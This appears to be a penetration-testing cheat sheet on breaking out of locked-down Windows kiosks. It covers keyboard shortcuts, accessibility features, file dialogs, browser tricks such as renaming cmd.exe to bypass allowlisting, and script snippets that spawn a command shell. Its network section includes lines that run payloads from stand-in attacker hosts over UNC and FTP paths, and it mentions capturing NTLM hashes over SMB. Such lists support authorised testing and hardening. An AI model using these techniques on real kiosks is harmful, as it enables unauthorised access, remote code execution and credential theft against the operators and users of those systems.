# Windows Kiosk Mode Breakout Techniques

## Keyboard Shortcuts

**Task Manager**: `Ctrl+Shift+Esc` → File → Run new task → Command shell access

**Run Dialog**: `Win+R` → Type `cmd.exe` or `powershell.exe` → Direct shell

**File Explorer**: `Win+E` → Navigate to system32 → Launch executables

**Help Dialog**: `F1` → Opens help system → May provide browser or settings access

**Desktop**: `Win+D` → Shows desktop → Access to desktop shortcuts and taskbar

**Switch Windows**: `Alt+Tab` → Reveals running applications → May expose hidden windows

**Close Window**: `Alt+F4` → Closes focused application → Potential escape from kiosk app

**Security Options**: `Ctrl+Alt+Del` → Security screen → Access Task Manager or lock options

**Quick Link Menu**: `Win+X` → Power user menu → Access administrative tools

**Switch Windows (Alternative)**: `Alt+Esc` → Cycle through windows → Navigate to system applications

**Task View**: `Win+Tab` → Opens task view → Reveals all running applications

**Ease of Access Centre**: `Win+U` → Opens accessibility centre → Settings and control panel access

**Lock Screen**: `Win+L` → Locks workstation → May reveal login screen options

**System Properties**: `Win+Pause` → Opens system information → Control panel access

## Accessibility Features

**Sticky Keys**: Press `Shift` 5 times → Accessibility dialog → Settings link → System access

**Mouse Keys**: `Shift+Alt+NumLock` → Accessibility dialog → Settings navigation → System access

**High Contrast**: `Shift+Alt+PrintScreen` → Accessibility settings → Control panel access

**Filter Keys**: Hold right `Shift` 8 seconds → Accessibility dialog → Settings access

**Toggle Keys**: Press `NumLock` 5 times → Accessibility dialog → Settings navigation

**On-Screen Keyboard**: `Win+R` → Type `osk.exe` → Full keyboard functionality → Bypass physical keyboard restrictions

## Dialog Boxes

**File Open Dialog**: `Ctrl+O` → File browser → Navigate to system32 → Execute binaries

**Print Dialog**: `Ctrl+P` → Print settings → Save as PDF/file → File browser access

**Save As Dialog**: File > Save As → File browser → Right-click > Open containing folder → Explorer access

**Browse Button**: Any browse/upload dialog → Navigate filesystem → Access system folders

**Address Bar Execution**: Type path in dialog address bar → `C:\Windows\System32\cmd.exe` → Direct execution

**Right-Click Context Menu**: In dialog windows → Help, What's This? → Browser or settings access

**Hyperlinks in Dialogs**: Click any link in error/info dialogs → Opens browser → Escape vector


### Browser-Based Kiosks

**Kiosk Mode Filename Allowlisting**: If MSedge is running → Copy cmd.exe / powershell.exe → Rename to MSedge.exe (try others) → Direct execution

**Developer Tools**: `F12` → Console tab → File operations → System access

**View Source**: `Ctrl+U` → Opens text editor (Notepad) → File menu access

**Address Bar**: Type `file:///C:/Windows/System32/cmd.exe` → Direct execution

**Certificate Import**: Tools → Internet Options → Certificates → Import → File browser

**Save Page**: `Ctrl+S` → Save dialog → File browser access

**External Protocol Handlers**: `mailto:test@test.com` `ftp://attacker/` `file://\\attacker\share` `\\attacker\share\file.exe`

**Download Files**: Force download prompt → Save As dialog → File browser

***Breakout Tool**: Visit external URLs → https://break.yxz.red

## Scripts

### Simple Batch File

### Save as `.bat` or `.cmd` extension

```batch
@echo off
cmd.exe /K
```

### VBScript (.vbs)

**Simple Shell:**
```vbscript
Set objShell = CreateObject("WScript.Shell")
objShell.Run "cmd.exe"
```

**With Arguments:**
```vbscript
Set objShell = CreateObject("WScript.Shell")
objShell.Run "cmd.exe /K whoami", 1, False
```

**File Operations:**
```vbscript
Set fso = CreateObject("Scripting.FileSystemObject")
Set file = fso.CreateTextFile("output.txt", True)
file.WriteLine "Data"
file.Close
```

### JScript (.js)

```javascript
var objShell = new ActiveXObject("WScript.Shell");
objShell.Run("cmd.exe");
```

### Execute Scripts

```cmd
wscript.exe script.vbs
cscript.exe script.vbs
wscript.exe script.js
```


### Microsoft Office

**VBA Macros**: Enable macros → Execute shell commands → Direct code execution

**Insert Object**: Insert → Object → Package → Browse to executable → Launch payload

**Hyperlinks**: Insert link → `file://` protocol → Local file execution

**Developer Tab**: File → Options → Customise Ribbon → Developer → ActiveX controls

## Network-Based Methods

**UNC Path Execution**: In any path field → `\\attacker-ip\share\payload.exe` → Remote execution

**Local UNC Path**: Type `\\127.0.0.1\c$\Windows\System32\cmd.exe` → Local execution bypass

**FTP Client**: Open FTP client → `!dir` command → Local filesystem access

**Network Share Browsing**: `\\attacker-ip\share` → SMB connection → File transfer/execution/NTLM Hash


## Appendix

### Common System Paths

```
C:\Windows\System32\cmd.exe
C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
C:\Windows\System32\osk.exe
C:\Windows\System32\taskmgr.exe
C:\Windows\System32\mspaint.exe
C:\Windows\System32\notepad.exe
C:\Windows\explorer.exe
```

### Environmental Variables for Path Bypass

```
%WINDIR%
%SYSTEMROOT%
%TEMP%
%APPDATA%
%USERPROFILE%
%PROGRAMFILES%
shell:System
shell:Administrative Tools
shell:Common Startup
```

### UNC Path Shortcuts

```
\\127.0.0.1\c$\Windows\System32
\\127.0.0.1\c$\Users\Public
\\attacker-ip\share\payload.exe
\\attacker-ip\share\tools
```

### File Dialog Commands

Type directly into file browser address bars or "Open" dialogs:
- System paths: `C:\Windows\System32\cmd.exe`
- Environmental variables: `%WINDIR%\System32\cmd.exe`
- UNC paths: `\\127.0.0.1\c$\Windows\System32\cmd.exe`
- Shell commands: `shell:System`
